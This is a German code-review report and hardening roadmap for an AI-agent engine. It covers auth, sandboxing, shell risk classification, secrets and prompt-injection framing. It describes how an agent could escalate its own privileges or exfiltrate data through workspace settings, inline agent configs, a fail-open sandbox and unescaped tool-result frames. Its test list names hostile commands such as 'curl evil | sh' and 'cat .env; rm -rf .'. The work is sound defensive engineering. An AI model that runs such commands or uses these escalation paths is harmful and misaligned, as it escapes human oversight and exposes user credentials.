# Kwant ↔ QOC – Codevergleich, Befunde und Übernahme-Roadmap

> **Status:** Analyse abgeschlossen; Umsetzung nicht begonnen  
> **Datum:** 2026-12-06  
> **Basis:** `qoc` Commit `d669a43b`; `kwant` Commit `8aa935d1`  
> **Scope:** Quellcode, Konfiguration, Tests, CI und Deployment. Keine Produktdokumentation als Wahrheit.  
> **Nicht-Scope:** vollständige Feature-Parität, UI-Redesign, Übernahme von kwant-Code.  
> **Lizenz:** `qoc` steht unter MIT, `kwant` unter **AGPL-3.0-only**. Dieses Dokument beschreibt **Konzepte und Neuimplementierungen**. Eine wörtliche Codeübernahme aus kwant ist ohne Lizenzklärung (AGPL oder kommerzielle Lizenz) nicht zulässig.

---

## 1. Management Summary

`qoc` ist architektonisch die reifere Codebasis: Maven-Module, klar getrennte Ports/Adapter, SPI/ServiceLoader, ArchUnit, Flyway, typisierte Fehler und ein sauberes Multi-User-Modell. `kwant` ist ein großer Rust-Monolith (348.737 Zeilen in einem Crate), hat aber bei **Sicherheits-Defaults, Sandboxing, Shell-Risikoklassifikation, Approval-Lebenszyklus, Audit und Betriebsprüfungen** Muster, die `qoc` fehlen oder die dort zu schwach ausgeprägt sind.

**Die zentrale Leitlinie:**

> Der Workspace eines Agenten ist **Datenraum**, niemals **Autoritätsraum**.  
> Alles, was Rechte, Authentifizierung, Provider-Endpunkte, MCP-Server oder Tool-Freigaben definiert, muss außerhalb des vom Agenten beschreibbaren Bereichs liegen.

**Priorisierte Kurzfassung:**

| Priorität | Thema | Warum zuerst? |
|---|---|---|
| **P0-1** | Workspace-Settings dürfen keine Autorität setzen | Ein Agent kann sich sonst selbst Rechte, Provider-URL, Passwort oder MCP-Server schreiben. |
| **P0-2** | Remote-Trust und `/mcp` absichern | `AuthMode.NONE` + `0.0.0.0` + standardmäßig aktives `/mcp` ergibt sonst unauthentifizierte Agentenausführung. |
| **P0-3** | Capability-Delegation bei `agent_create`/Inline-Agenten | Eingeschränkte Agenten können vollberechtigte Tochter-Agenten erzeugen und persistieren. |
| **P0-4** | Sandbox fail-closed, Bind-Liste, Prozessbaum | bwrap fällt still auf Host-Ausführung zurück und bindet derzeit zu viel (u. a. `~/.ssh`). |
| **P0-5** | Shell-Risikoklassifikation und „Immer erlauben“ | Einmalige Freigaben werden zu breiten Mustern, die die UI nicht anzeigt. |
| **P1-1** | Secrets, Logs, LLM-Trace | Credentials liegen plaintext in der DB; Prompts und Tool-Outputs landen standardmäßig im Trace. |
| **P1-2** | Audit und Approval-Lebenszyklus | Audit speichert nur `(seq,type,time)`; „Always allow“ ist nicht auflistbar/widerrufbar. |
| **P1-3** | Egress und Dateizugriffe | URL-Prüfung ist literal, DNS-Rebinding möglich; Dateizugriff hat ein TOCTOU-Fenster. |
| **P1-4** | Prompt-Injection und Taint | Tool-Result-Frames sind nicht escaped; Regex-Guardrail ist keine belastbare Grenze. |
| **P1-5** | CI, Doctor, Budgets, Server-Persistenz | Ein Ubuntu-Job und skipped Integrationstests verdecken SQL-/Sandbox-Regressionen. |

**Was `qoc` auf keinen Fall übernehmen sollte:** den Monolithen, das Single-User-Auth-Modell, die grobe Bot-Tool-Freigabe, die 172 Tabellen/80 Startup-Migrationen, die Python-Sidecar und die chat-spezifische Produktflut. `qoc` hat hier bereits die bessere Struktur.

---

## 2. Datenbasis und Methodik

### 2.1 Vergleichsbasis

| Metrik | `qoc` | `kwant` |
|---|---:|---:|
| Sprache/Runtime | Java 21, Quarkus 3.40 | Rust, Axum 0.7, Tokio |
| Dateien | 1.329 Java-Dateien | 510 Rust-Dateien |
| Zeilen gesamt | 130.167 | 348.737 |
| Main-Code | 85.959 | ca. 212.500 (ohne `tests/`) |
| Test-Code | 44.208 | 136.235 (nur `tests/`) |
| Testfälle | 1.958 (laut `review1204`) | 6.027 Testfunktionen |
| Module | 16 Maven-Module | 1 Crate, 30 Top-Level-Module |
| Migrationen | 44 Flyway-SQL-Dateien | 172 `CREATE TABLE` in 69 Dateien, 80 Startup-Schritte |
| HTTP-Flächen | Quarkus-Ressourcen | 484 Routen, ca. 630 `/api`-Pfade |
| Persistenz | PostgreSQL/SQLite/Memory, Journal, Claims | SQLite, WAL, `BEGIN IMMEDIATE`, `secure_delete` |
| Auth | Principal, Rollen, OIDC, Basic, Proxy | einzelner API-Token + Browser-Sessions |
| UI | React 19/React Flow, feature-orientiert | React 18, ein großer `App.tsx` (5.801 Zeilen) |
| CI | ein Ubuntu-Job | Linux/macOS/Windows + Docker-/E2E-/Perf-Jobs |

### 2.2 Was tatsächlich geprüft wurde

- vollständige Modul- und Paketstruktur beider Projekte,
- Auth-, Permission-, Approval-, Sandbox-, Tool-, MCP-, Secret- und Audit-Pfade,
- Datenbank-/Migrationsstruktur,
- Tests und CI-Konfiguration,
- Konfigurationsdefaults und Startskripte,
- bestehende QOC-Reviews (`docs/meta/reviews/2026-12-04-engine-review.md`) und der aktive Hardening-Plan (`plans/active/quarkus-workflow-runner-hardening.md`).

### 2.3 Grenzen dieser Analyse

- Es wurde kein vollständiger `mvn verify`-Lauf für `qoc` und kein vollständiger `cargo test`-Lauf für `kwant` durchgeführt.
- Die Befunde sind Code- und Konfigurationsbefunde; sie wurden nicht als Exploit gegen ein laufendes System verifiziert.
- Einige Risiken sind deploymentspezifisch (z. B. `start-host.sh` mit `0.0.0.0`); das ist im jeweiligen Abschnitt ausdrücklich genannt.
- `kwant` ist funktional viel breiter; ein Feature-für-Feature-Vergleich ist nicht Ziel dieses Dokuments.

---

## 3. Ist-Stand QOC

### 3.1 Stärken

| Bereich | Umsetzung |
|---|---|
| Schichtung | `engine.core` ist frei von Quarkus/HTTP/Jackson; Ports/Adapter, ArchUnit |
| Erweiterbarkeit | SPI/ServiceLoader für Addons, `native-core`-Profile, `ToolContributor`/`NodeContributor` |
| Persistenz | Flyway, PostgreSQL/SQLite/Memory, getypte Stores, Contract-Tests |
| Fehler | `Option`, `Result`, sealed Interfaces, `Aborted`/`Defect`/`StoreFailure` |
| Multi-User | `Principal`, Rollen, OIDC, Trusted-Proxy, Session-Ownership |
| Workflows | GraphCompiler, semantische Validierung, Gates, HITL, Subworkflows, Resume |
| Zustand | Journal, Claims/Leases, Snapshots, Recovery |
| Tool-Laufzeit | Approval-Kette, Output-Bounding, Tool-Output-Store, Result-Cache, Idempotenz |
| Tests | JaCoCo 80 %, ArchUnit, Testcontainers, 369 Testdateien |
| UI | React Flow, Chat, Runs, HITL, Agenten, Settings; kleinere, feature-orientierte Struktur |

### 3.2 QOC-spezifische Schwachstellen, die bereits bekannt sind

`docs/meta/reviews/2026-12-04-engine-review.md` nennt u. a.:

- Shell-Allowlist per Wildcard/Substring,
- Claim-Double-Release,
- unerwartete `RuntimeException` als retryable,
- `read` lädt ganze Dateien vor der Begrenzung,
- MCP-stdio ohne ID-Korrelation,
- God-Method `runPrompt`,
- geschluckte Persistenzfehler,
- Session-Move nicht persistiert,
- Dead Code mit Tests.

Dieses Dokument ergänzt diese Liste um die **kwant-Vergleichsperspektive** und priorisiert die sicherheitskritischen Punkte.

---

## 4. Ist-Stand Kwant

### 4.1 Stärken (übernommene Muster)

- **Lokale/Remote-Erkennung:** Peer, Host, Forwarded-Header; Tokenzwang für nicht-lokale Requests.
- **Approval-Ledger:** Tool, Argumente, Entscheidung, Grund, Kontext; late approvals und Expiry.
- **Shell-Risiko:** quote-aware Lexer, Allowlist, fail-closed, Read-only-Erkennung.
- **Agent-VM:** kein Netz, Credential-Broker, Stand-in-Credentials, Request-Cap, fail-closed.
- **Dateizugriff:** `openat` + `O_NOFOLLOW`, `read_capped`, fd-relative Pfade.
- **Git:** `GIT_*`-Bereinigung, keine Hooks, Allowlist, DNS-Pinning, Ressourcenlimits.
- **Secrets:** redigierte `Debug`-Ausgaben, AES-GCM-Vault, `secure_delete`, Hash-Logs.
- **Prompt-Injection:** unverwechselbare Frame-Marker, Taint, „always ask“-Floors, Fresh-Eyes.
- **Betrieb:** `doctor`, `run-check`, Prozessgruppen, OOM-Erkennung, Windows-Job-Objekte.

### 4.2 Schwächen (nicht übernehmen)

- 348k Zeilen in einem Crate, 41-Feld-`AppState`, 8.542-Zeilen-`routes.rs`,
- 172 Tabellen, 80 Startup-Migrationsschritte, 246 `SELECT *`,
- über 1.100 verschluckte Fehler (`let _ =`),
- „Always allow“ pro Tool (für `Bash` = alle Kommandos),
- Host-Modus ohne echte Isolation; Sicherheitsgrenze ist der OS-Benutzer,
- Python-Laya-Sidecar,
- sehr breite, chat-spezifische Produktoberfläche.

---

## 5. Dimensionsvergleich

| Dimension | QOC | Kwant | Empfehlung |
|---|---|---|---|
| Architektur | Modular, Ports/Adapter, SPI | Monolith, God Object | **QOC behalten** |
| Persistenz | Flyway, mehrere Backends | Eigene Migrationen, viele Tabellen | **QOC behalten**, SQLite-Härtung ergänzen |
| Auth | Multi-User, OIDC/Proxy/Rollen | Single-User-Token, lokale Sessions | **QOC behalten**, sichere Defaults von kwant übernehmen |
| Permissions | Regeln, Policies, Rollen, AskModes | Broker, Karten, Floors | **Hybrid:** QOC-Regeln + kwant-Lebenszyklus |
| Shell-Risiko | Einfacher Scanner | Fail-closed-Classifier | **Kwant-Muster übernehmen** |
| Sandbox | bwrap, fail-open | Agent-VM, fail-closed, Broker | **Kwant-Muster übernehmen** |
| Egress | Workflow-Policy gut, Tools literal | DNS-Prüfung, Pinning | **Vereinheitlichen und härten** |
| Dateizugriff | realPath-Prüfung, TOCTOU | fd-relative, no-follow | **Kwant-Muster übernehmen** |
| Secrets | Plaintext-Credentials, Trace | Vault, Redaction, Hash-Logs | **Kwant-Muster übernehmen** |
| Prompt-Injection | Tool-Frames, Regex | Frame-Marker, Taint, Floors | **Ausbauen** |
| Audit | Typ/Zeit | Ledger + `run-check` | **Kwant-Tiefe übernehmen** |
| Tests/CI | ArchUnit/Coverage/Flyway | Matrix, Docker, E2E, Perf | **Kombinieren** |
| Betrieb | Health/OTel, aber wenig Doctor | Doctor, Run-Check | **Doctor/Run-Check ergänzen** |
| Frontend | Feature-orientiert | PWA/A11y/Perf, aber monolithisch | **QOC behalten**, ausgewählte UX übernehmen |
| Budgets/Scheduling | Workflow-Budget, Trigger-Node | Tages-/Monatsbudgets, Routines | **P2: ergänzen, wenn Produktbedarf** |

---

## 6. Befunde im Detail

### 6.1 P0-1 – Workspace-Settings definieren Autorität

**Befund:**

`EngineConfig.load()` merged globale und Projekt-Settings:

- `quarkus/src/main/java/de/augmentia/oc/engine/http/EngineConfig.java:196-240`

Das Projekt kann u. a. setzen:

- `auth.password` (`:238-240`),
- `provider.url` (`:235-237`),
- `agents` und deren `permissions` (`:244ff`),
- `mcpServers`.

`SecurityConfig` liest `security.mode` und `security.trustedProxies` ebenfalls aus dem Projekt; bei Trusted Proxies gewinnt das Projekt:

- `quarkus/src/main/java/de/augmentia/oc/engine/http/security/SecurityConfig.java:30,39-47,96-105`

`engine.settings.workspace-enabled` ist standardmäßig `true`:

- `quarkus/src/main/resources/application.properties:38`

Der Kommentar in `EngineConfig.java:197-199` behauptet, Agents/Permissions kämen nur aus der globalen Datei; der Code darunter erlaubt sie aus dem Projekt (`:213-220`). Das ist ein Widerspruch.

**Risiko:**

Ein Agent schreibt `settings.json` in seinen Workspace. Beim nächsten Reload oder Neustart kann diese Datei:

- den LLM-Endpunkt auf einen Angreifer-Server umbiegen und damit Prompts/Tool-Outputs exfiltrieren,
- das Basic-Auth-Passwort ändern,
- neue Agenten mit `*`-Rechten definieren,
- MCP-Server mit beliebigen Kommandos hinzufügen,
- Trusted Proxies verändern.

Das ist besonders relevant, weil QOC Agenten genau in Repositories arbeiten lässt, die potenziell fremden Code und fremde `settings.json`-Dateien enthalten.

**Kwant-Muster:**

- Settings/Secrets liegen im Data-Dir außerhalb des Bot-Workspace.
- Änderungen an Settings, Agenten, Teams, MCP-Servern und Passwörtern laufen über person-only-Routen.
- Der Workspace kann die eigene Autorität nicht erhöhen.

**Änderung:**

1. **Owner-Config** und **Projekt-Config** strikt trennen:
   - Owner-Config: global, `0600`, außerhalb jedes Agenten-Workspace, nur Admin/Person.
   - Projekt-Config: nur unkritische Felder (Modell-ID, Skill-Auswahl, Prompt-Ergänzungen).
2. Projekt-Whitelist einführen; `auth`, `security`, `provider.url`, `mcpServers`, `agents`, `permissions`, `tools`, `credentials` im Projektkontext ignorieren und laut loggen.
3. `SecurityConfig` darf Projektdateien für `security.mode`/`trustedProxies` gar nicht lesen.
4. `engine.settings.workspace-enabled` für sicherheitsrelevante Schlüssel wirkungslos machen.
5. Bestehende Installationen: unsichere Projekt-Keys erkennen, warnen und einmalig ignorieren; keine stille Übernahme.

**Tests/Akzeptanz:**

- Test schreibt bösartige `settings.json` in den Workspace (`provider.url`, `auth.password`, `agents` mit `*`, `mcpServers`) und prüft, dass keine Änderung wirksam wird.
- Test prüft, dass ein Agent die Datei schreiben, aber die Serverkonfiguration nicht ändern kann.
- `mvn verify` und `node docs/tools/check-docs.mjs` grün.

**Aufwand:** 2–3 Personentage.

---

### 6.2 P0-2 – Remote-Trust, lokaler Admin und `/mcp`

**Befund:**

`BasicAuthFilter` setzt bei `AuthMode.NONE` für **jede** Anfrage `Principal.localAdmin()`:

- `quarkus/src/main/java/de/augmentia/oc/engine/http/BasicAuthFilter.java:80-85`

`start-host.sh` bindet standardmäßig auf `0.0.0.0` und setzt Allow-all:

- `start-host.sh:72,75,138`

`application.properties` bindet selbst sicher auf `127.0.0.1` (`:142`), aber der Host-Start tut das Gegenteil.

Weitere Befunde:

- `X-QOC-User` wird in `AuthMode.NONE` ungeprüft übernommen (`SessionAccessGuard.java:37-47`).
- `/mcp` ist standardmäßig aktiv (`McpServerResource.java:37-38`), hat keine eigene Authentifizierung außer optionalem OAuth (`:56-65`).
- `qoc_run_agent_with_config` erlaubt Inline-Agenten (`:218-236`).
- `sessionMode=reuse` prüft keine Session-Ownership (`:239-280`).
- `AuthMode.from()` macht aus unbekannten Werten still `NONE` (`AuthMode.java`), ein Tippfehler in der Konfiguration deaktiviert damit die Authentifizierung.

**Angriffsszenario (deploymentabhängig):**

Auf einem Host, der mit `start-host.sh` läuft, kann ein LAN-Client `POST /mcp` senden. Die Inline-Config kann `rolesAllowed: ['*']`, `toolAllow: ['*']` und `permissions: '* * allow'` enthalten. `AgentAccess.allowed` akzeptiert `*`; der Agent läuft mit `localAdmin`-Rechten. Das ist effektiv unauthentifizierte Agenten-/Tool-Ausführung inklusive Shell.

**Kwant-Muster:**

- `is_local()` prüft Peer-IP **und** Host **und** Forwarded-Header (`src/server/auth.rs:530-543`).
- Remote ohne Token → 401.
- MCP-Gateway pro Turn tokenisiert, nicht global offen.
- Personen-only-Routen zentral geschützt.
- Connected-Agent-Tokens gelten nur für ihren Endpunkt.

**Änderung:**

1. `BasicAuthFilter`: `localAdmin` nur bei Loopback-Peer **und** Loopback-Host; sonst 401.
2. `SessionAccessGuard`: `X-QOC-User` nur im Loopback-Modus; besser durch eine echte lokale Session ersetzen.
3. `AuthMode.from()`: ungültige/fehlende Werte → Start verweigern (fail-closed); `SecurityConfig.mode()` ebenso.
4. `start-host.sh`: Standard `127.0.0.1`; `0.0.0.0` nur explizit und mit erzwungener Auth.
5. `/mcp` standardmäßig deaktivieren oder mit eigenem, kurzlebigem MCP-Token (Scopes: Agenten, Tools, Sessions) schützen. Nicht das UI-/Admin-Token verwenden.
6. `sessionMode=reuse`: `accessGuard.requireAccess(sessionId)` und Owner-Prüfung.
7. Inline-Agent-Configs: `permissions`, `mcpServers`, `rolesAllowed`, `toolAllow` nicht aus dem Request übernehmen; auf Aufrufer-Rechte schneiden.
8. Tests: Remote ohne Token → 401; `X-QOC-User` remote → 401/403; `/mcp` ohne Token → 401; fremde Session → 403.

**Aufwand:** 2–4 Personentage.

---

### 6.3 P0-3 – Capability-Eskalation durch Agent-Erstellung

**Befund:**

`AgentCreateTool` setzt bei fehlendem `toolAllow` `List.of("*")`:

- `engine-addon-agent-authoring/src/main/java/de/augmentia/oc/engine/runtime/tool/agent/AgentCreateTool.java:50-51`

Beim Persistieren erzeugt es Markdown mit:

```yaml
toolAllow: [*]
mcpServers: ['*']
permissions:
  - action: '*'
    resource: '*'
    effect: allow
```

- `AgentCreateTool.java:92-96`

`AgentCatalogueAuthoringPort` erzeugt zusätzlich eine `AgentConfig` mit `Rule("*","*",ALLOW)`:

- `quarkus/src/main/java/de/augmentia/oc/engine/http/AgentCatalogueAuthoringPort.java:33-36`

`persistent=GLOBAL` schreibt nach `~/.config/opencode/agents`:

- `quarkus/src/main/java/de/augmentia/oc/engine/http/AgentCatalogue.java:164-190`

**Risiko:**

Ein eingeschränkter Agent, der `agent_create` und `subagent` darf, kann sich einen vollberechtigten Tochter-Agenten bauen und ausführen. Mit `GLOBAL` überlebt dieser Agent als Backdoor den Neustart. `McpServerResource.qoc_run_agent_with_config` hat denselben Effekt über eine Inline-Config.

**Kwant-Muster:**

- Bot-/Team-Erstellung und Änderungen sind person-only oder laufen über eine Hire-Policy mit Approval.
- Ein Bot kann sich keine zusätzlichen Tools/Rechte genehmigen.
- „Always allow“ ist eng an Bot + Konversation gebunden und widerrufbar.

**Änderung:**

1. Neue Agenten erben standardmäßig die **Schnittmenge** aus Aufrufer-Tools und Aufrufer-Permissions; `*` nur für Admin/Person.
2. `agent_create` entfernt autoritätsrelevante Felder aus dem Input und schneidet `toolAllow`/`toolDeny` auf die Aufrufermenge.
3. `persistent=GLOBAL` nur nach expliziter Admin-/Personen-Bestätigung; für Bots höchstens `LOCAL` oder `NONE`.
4. Generiertes Markdown: least privilege, keine `* * allow`-Regel, keine `mcpServers ['*']`.
5. `agent_create`/`subagent` als privilegierte Aktion behandeln (Approval-Karte oder person-only).
6. Tests: eingeschränkter Agent kann keinen mächtigeren Agenten erzeugen; `GLOBAL` ohne Admin wird abgelehnt; Inline-MCP-Config kann keine Rechte erhöhen.

**Aufwand:** 3–4 Personentage.

---

### 6.4 P0-4 – Sandbox ist fail-open und zu breit

**Befund:**

`SandboxedProcessRunner` prüft bwrap beim Start; wenn bwrap fehlt oder keine Namespaces bauen kann, wird `bwrapPath=null` gesetzt und still auf den ungesandboxten `JdkProcessRunner` zurückgefallen:

- `engine/src/main/java/de/augmentia/oc/engine/adapter/process/SandboxedProcessRunner.java:61-68`, `:79-81`

`start-host.sh:75` deaktiviert die Sandbox sogar explizit, weil der Host keine unprivilegierten User-Namespaces hat.

Die Sandbox bindet `/home`, `/etc`, `/var`, `/opt`, `/run` read-only:

- `SandboxedProcessRunner.java:112-146`

Damit sind `~/.ssh`, `~/.aws`, `~/.config`, `/etc`-Secrets lesbar, solange der Prozess als derselbe User läuft (`uid=-1` Default, `application.properties:114`). Ein Netzwerk-Namespace wird nicht getrennt (`--unshare-net` fehlt).

`JdkProcessRunner` killt bei Timeout nur den direkten Prozess, nicht dessen Descendants:

- `engine/src/main/java/de/augmentia/oc/engine/adapter/process/JdkProcessRunner.java:36-50`

**Kwant-Muster:**

- Agent-VM `prepare_turn` ist fail-closed: fehlt Docker, Image, Broker, Container oder Credential, wird der Turn mit einem klaren Refusal-Code abgelehnt.
- Kein Netz; nur ein Unix-Socket-Broker mit Pfad-/Header-Allowlist und Request-Cap.
- Stand-in-Credentials im Container; der Broker setzt das echte Credential nur für erlaubte Upstream-Pfade ein.
- Prozessgruppen killen den ganzen Baum; OOM-Handling.
- Logs enthalten Hashes, keine Secrets.

**Änderung:**

1. `ENABLE_SANDBOX=true` + bwrap nicht verfügbar = Startfehler oder explizites `DANGER_FULL_ACCESS`. Kein stiller Fallback.
2. Sandbox-Status in `/api/health`/UI: `active`, `mode`, `bwrap`, `reason`.
3. Bind-Liste stark reduzieren:
   - `/usr`, `/bin`, `/sbin`, `/lib*` read-only,
   - nur benötigte `/etc`-Dateien (CA-Zertifikate, `resolv.conf`, `hosts`, `passwd`, `group`, Locale), nicht ganz `/etc`,
   - Workspace rw/ro,
   - `/tmp` tmpfs,
   - Extra-Writes nur explizit.
4. Standardmäßig eigenen uid/gid verwenden, nicht `-1`.
5. `--unshare-net` oder einen Netzwerk-Proxy mit Allowlist einführen; mindestens einen „no network“-Modus.
6. `JdkProcessRunner`: bei Timeout alle Descendants killen (`ProcessHandle.descendants()` oder Prozessgruppe). Test mit `sh -c 'sleep 60'` und `sh -c 'sleep 60 &'`.
7. Tests: Sandbox fehlt → Turn abgelehnt; `~/.ssh` im Sandbox-Modus nicht lesbar; Timeout hinterlässt keinen Kindprozess.

**Aufwand:** 4–6 Personentage.

---

### 6.5 P0-5 – Shell-Allowlist und „Immer erlauben“

**Befund:**

`PortableScanner` teilt Kommandos mit einem einfachen Regex (`&&`, `||`, `;`, `|`) und ignoriert Quoting:

- `engine/src/main/java/de/augmentia/oc/engine/core/shell/scan/PortableScanner.java:38-60`

`prefixOf` bildet z. B. `git status` oder `cat`; der gespeicherte Always-Pattern ist `prefix + " *"`:

- `PortableScanner.java:76-83`

`PermissionRules` wertet Regeln mit `Wildcard` aus; `*` ist `.*`, die letzte passende Regel gewinnt:

- `engine/src/main/java/de/augmentia/oc/engine/core/eval/PermissionRules.java:111-121`
- `engine/src/main/java/de/augmentia/oc/engine/core/pattern/Wildcard.java:30-70`

`ContextBuilder` warnt vor Substring-Regeln (`ContextBuilder.java:64-69`), aber Nutzer/Agenten können sie weiterhin konfigurieren.

Die HITL-UI zeigt `save`-Patterns nicht an (`apps/reactflow/src/pages/HITL.tsx:320-350`): „Immer erlauben“ speichert etwas, das der Nutzer nicht sieht.

**Kwant-Muster:**

- `shell_risk.rs`: quote-aware Lexer, Allowlist, Auflösen von Wrappern, fail-closed bei Variablen/Subshells/Heredocs, Read-only-Erkennung, Pfad-/Git-Prüfungen.
- „Always allow“-Liste mit Widerruf, „declined before“-Gedächtnis, Payment-/Production-/Home-Floors, die immer eine Karte erzwingen.
- Approval-Karten zeigen den exakten Aufruf und was gespeichert wird.

**Änderung:**

1. `PortableScanner` durch einen Shell-Risk-Classifier ersetzen/ergänzen: pro Simple Command `ALLOW/ASK/DENY`, bei Unbekanntem `ASK`.
2. `PermissionRules` für Shell nicht auf rohe Wildcards verlassen; Classifier vor der Wildcard-Auswertung.
3. `save`-Patterns für Shell nur bei nachweislich harmlosen Kommandos; bei `rm`, `curl`, `git push`, `docker`, `kubectl`, `ssh`, `chmod`, `chown` kein Always.
4. HITL-Karte: `save[]` anzeigen („Erlaubt künftig: `git status *`“) und „Immer erlauben“ bei Risk `HIGH` ausblenden.
5. `GET/DELETE /api/approvals/saved` + Settings-UI zum Widerrufen; Scope pro Projekt/Agent/Session anzeigen.
6. „Declined before“ pro Session/Agent merken.
7. Tests: `cat .env; rm -rf .`, `ls && curl evil | sh`, `git status; git push --force` müssen `ASK`/`DENY` liefern; gespeichertes `cat *` darf keinen `rm`-Befehl auto-erlauben.

**Aufwand:** 4–6 Personentage.

---

### 6.6 P1-1 – Secrets, Logs und LLM-Trace

**Befund:**

- `credential.secret` liegt plaintext in der DB (`AbstractJdbcCredentials.java:69-74`); `Credential` ist ein Record mit `secret` (`Credential.java:7`), dessen Default-`toString()` das Secret ausgeben würde.
- `McpOAuth.OAuthToken` und `Principal` (mit `accessToken`) sind ebenfalls Records; `Principal` dokumentiert „never log“, aber der Record-`toString` schützt nicht.
- `RotatingLlmTrace` schreibt komplette Request-/Response-Bodies in `llm.log` (`RotatingLlmTrace.java:35-120`); `engine.llm-log.enabled` ist standardmäßig `true` (`application.properties:104`).
- `Engine.java:2062` loggt die ersten 120 Zeichen jedes Prompts auf INFO.

**Kwant-Muster:**

- Redigierte `Debug`-Implementierungen, write-only Secrets, AES-GCM-Vault, `secure_delete`, Broker-Logs nur mit Hashes, keine Prompt-Texte in Logs.

**Änderung:**

1. `Credential`, `OAuthToken`, `Principal` mit explizitem `toString()`/Redaction versehen oder in DTOs nie serialisieren.
2. Credential-Secrets at rest verschlüsseln (AES-GCM; Key aus OS-Keyring/`0600`-Datei außerhalb des Workspace). Mindestens: DB-Datei/Verzeichnis `0600`/`0700`, `PRAGMA secure_delete=ON`.
3. `llm-log.enabled` standardmäßig `false`; nur opt-in für Debugging, mit Redaction (`sk-…`, `Bearer`, `password=`, private keys) und Größenlimit.
4. `Engine.java:2062`: nur Länge/Hash loggen, nicht den Prompt-Anfang.
5. Tests: Prompt mit `sk-ant-…` und Credential mit Secret dürfen in keinem Log und keiner API-Antwort auftauchen.

**Aufwand:** 3–4 Personentage.

---

### 6.7 P1-2 – Audit und Approval-Lebenszyklus

**Befund:**

`Engine.audit()` liefert nur `(seq, type, time)` (`Engine.java:1553-1568`). Es gibt keine dauerhafte Aufzeichnung von Tool, Argumenten, Entscheidung, Regel, Grund oder Ausführendem.

`ApprovalStore` speichert „Always“ projektweit (`ApprovalStore.java:8-13`), aber es gibt keinen REST-Endpunkt zum Auflisten/Widerrufen. Die HITL-UI zeigt `save`-Patterns nicht an (`HITL.tsx:320-350`).

**Kwant-Muster:**

- Jeder Call erzeugt einen Approval-Datensatz mit Tool, Parametern, Entscheidung (`allowed_once`, `always_allowed`, `auto_allowed`, `denied`, `expired`), Grund und Kontext.
- `run-check` findet Calls, die ohne Card liefen.
- Späte Approvals starten einen neuen Turn; abgelaufene Karten werden aufgeräumt.
- „Always“ ist widerrufbar und pro Bot/Konversation gescoped.

**Änderung:**

1. `tool_audit`-Tabelle mit `tool`, `action`, `resource(s)`, `decision`, `matched_rule`, `principal`, `session`, `run`, `args_hash`/maskierten Args, `duration`, `exit`, `sandbox_state`.
2. `qoc audit verify --since 7d`: findet Shell-/Write-Calls ohne Permission-Entscheidung, Auto-Allows durch `* *`-Regeln und Calls mit inaktivem Sandbox-Status.
3. `GET/DELETE /api/approvals/saved` + UI-Liste „Erlaubt ohne Nachfrage“ mit Widerruf.
4. Audit-Retention für Sicherheitsereignisse deutlich länger als 2 Tage; getrennt von Session-Retention.
5. Test: Nach Neustart sind pending approvals sichtbar, ein spätes „Allow“ resumed die Session, ein „Always“ ist widerrufbar.

**Aufwand:** 4–6 Personentage.

---

### 6.8 P1-3 – Egress und Dateizugriffe

**Befund:**

- `UrlSafety` prüft nur literale IPs/Hostnamen (`UrlSafety.java:34-60`). Ein DNS-Name, der auf `127.0.0.1` oder `169.254.169.254` zeigt, kommt durch.
- `HttpEgressPolicy` für Workflows löst zwar auf (`:112-142`), aber `WebFetchTool`/`SecureRestTool` nutzen `UrlSafety`.
- `FileAccess.realPath` prüft Symlinks vor dem Zugriff; danach schreibt `NioFileSystem.write` per Pfad (`Files.write`), was einem Symlink folgt. Zwischen Prüfung und Schreiben ist ein Race möglich.
- `ReadTool` liest die ganze Datei, bevor die 50-KB-/2.000-Zeilen-Grenze greift (QOC-Review P0-4); `NioFileSystem.read` nutzt `Files.readAllBytes`.

**Kwant-Muster:**

- `fetch_risk` löst alle DNS-Adressen auf und prüft jede; `public_only` pinnt die geprüfte Adresse.
- `safe_fs` nutzt `openat` + `O_NOFOLLOW` + `read_capped`; fd-relative Zugriffe verhindern TOCTOU.

**Änderung:**

1. `UrlSafety` und `HttpEgressPolicy` zu einer gemeinsamen Policy machen: alle DNS-Antworten prüfen, private/link-local/metadata blockieren, Redirects erneut prüfen, optional IP-Pinning.
2. Datei-I/O descriptor-relativ und mit `NOFOLLOW` implementieren; mindestens `Files.newByteChannel` mit `NOFOLLOW_LINKS` und Größenprüfung vor dem Lesen.
3. `read` streamt und bricht nach `MAX_BYTES`/`MAX_LINES` ab, statt erst alles zu laden.
4. Tests: DNS-Name auf `127.0.0.1` wird blockiert; Redirect auf Metadata wird blockiert; Symlink-Swap außerhalb des Workspace schlägt fehl; große Datei wird bounded gelesen.

**Aufwand:** 3–4 Personentage.

---

### 6.9 P1-4 – Prompt-Injection und Taint

**Befund:**

`ConversationFolding.wrapToolResult` klammert Tool-Ergebnisse in `<tool-result …>…</tool-result>` – ein guter Anfang. Aber der Body wird **nicht escaped**; ein Tool-Output mit `</tool-result>` kann aus dem Frame ausbrechen.

`BuiltInGuardrails.PROMPT_INJECTION_CHECK` ist nur ein Regex auf Tool-Input (`BuiltInGuardrails.java:84-99`), kein Schutz gegen Web-/E-Mail-/A2A-/MCP-Outputs. Workspace-`AGENTS.md` und Skills werden als Projektkontext geladen und können Anweisungen enthalten.

**Kwant-Muster:**

- `neutralise_frame_markers` entschärft Frame-Marker in Inhalten und Namen.
- Peer-/Customer-/Agent-Nachrichten sind explizit als „nicht die Person“ markiert.
- Taint-Tracking erzwingt bei unsicheren Turns Karten.
- `fresh_eyes` sieht nur den Prompt.

**Änderung:**

1. In `wrapToolResult` und `ChatContextReducer.reduce` alle Vorkommen von `</tool-result` (case-insensitiv) und `&`/`<` im Body escapen; Namen/IDs ebenfalls sanitisieren.
2. Tool-Ergebnisse mit Quelle/Trust-Level versehen: `trusted=person`, `trusted=workspace`, `untrusted=web/email/a2a/mcp`. Ein Taint-Flag pro Turn setzen, sobald untrusted content gelesen wurde.
3. Bei Taint: `shell`, `write`, `delete`, `email`, `agent_create` und `subagent` immer ask (oder deny), unabhängig von `allow-all`.
4. `AGENTS.md`/Skills als `<project-instructions>` rahmen und im Systemprompt sagen, dass sie keine Sicherheitsregeln überschreiben.
5. Regex-Guardrail nur als Warnung, nicht als harte Autoritätsgrenze.
6. `fresh-eyes`-Modus für Reviewer: keine History, keine Tools außer `submit_result`.

**Aufwand:** 4–6 Personentage.

---

### 6.10 P1-5 – CI, Testdisziplin, Doctor und Budgets

**Befund:**

- Ein einziger Ubuntu-CI-Job (`.github/workflows/ci.yml`), `mvn verify` + Docs + Testinventar + Catch-Guard.
- Keine Windows-/macOS-Matrix, keine Docker-/Postgres-E2E, kein Playwright im CI, kein Dependency-/Secret-Scan.
